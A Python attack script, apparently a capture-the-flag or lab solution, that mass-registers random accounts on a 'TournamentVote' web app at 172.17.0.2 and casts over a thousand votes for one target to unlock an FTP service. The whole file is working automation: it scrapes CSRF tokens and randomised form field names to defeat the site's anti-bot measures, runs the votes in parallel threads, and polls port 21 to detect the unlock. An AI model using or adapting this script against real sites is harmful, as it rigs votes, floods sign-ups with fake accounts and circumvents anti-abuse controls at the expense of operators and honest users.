#!/usr/bin/env python3
"""
Automatiza el registro masivo de cuentas y la emisión de votos en
TournamentVote para superar el umbral de 1000 votos y habilitar el FTP.
"""
import re
import sys
import random
import string
import socket
import requests
from concurrent.futures import ThreadPoolExecutor

BASE = "http://172.17.0.2"
TARGET = sys.argv[1] if len(sys.argv) > 1 else "xXShadowXx"
TOTAL = int(sys.argv[2]) if len(sys.argv) > 2 else 1005
WORKERS = int(sys.argv[3]) if len(sys.argv) > 3 else 10


def port_open(port: int = 21) -> bool:
    try:
        with socket.create_connection(("172.17.0.2", port), timeout=1):
            return True
    except OSError:
        return False


def one_vote(_: int) -> bool:
    s = requests.Session()
    user = "fan_" + "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
    pwd = "FanPass!" + "".join(random.choices(string.ascii_letters + string.digits, k=6))
    try:
        s.post(BASE + "/signup.php", data={"username": user, "password": pwd},
               allow_redirects=True, timeout=10)
        r = s.get(BASE + "/vote.php", timeout=10)
        csrf = re.search(r'name="_csrf" value="([^"]+)"', r.text)
        field = re.search(r'name="(f[0-9a-f]+)"', r.text)
        if not csrf or not field:
            return False
        s.post(BASE + "/vote.php",
               data={"_csrf": csrf.group(1), field.group(1): TARGET}, timeout=10)
        return True
    except requests.RequestException:
        return False


def main() -> None:
    print(f"[*] Objetivo: {TARGET} | meta: {TOTAL} votos | hilos: {WORKERS}")
    ok = 0
    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        for i, res in enumerate(pool.map(one_vote, range(TOTAL)), 1):
            ok += bool(res)
            if i % 100 == 0 or i == TOTAL:
                opened = port_open(21)
                estado = "ABIERTO" if opened else "cerrado"
                print(f"[+] {i:4d}/{TOTAL} votos emitidos={ok:4d} | FTP 21: {estado}", flush=True)
                if opened:
                    print("[!] Umbral superado: servicio FTP habilitado en 172.17.0.2:21")
                    break


if __name__ == "__main__":
    main()
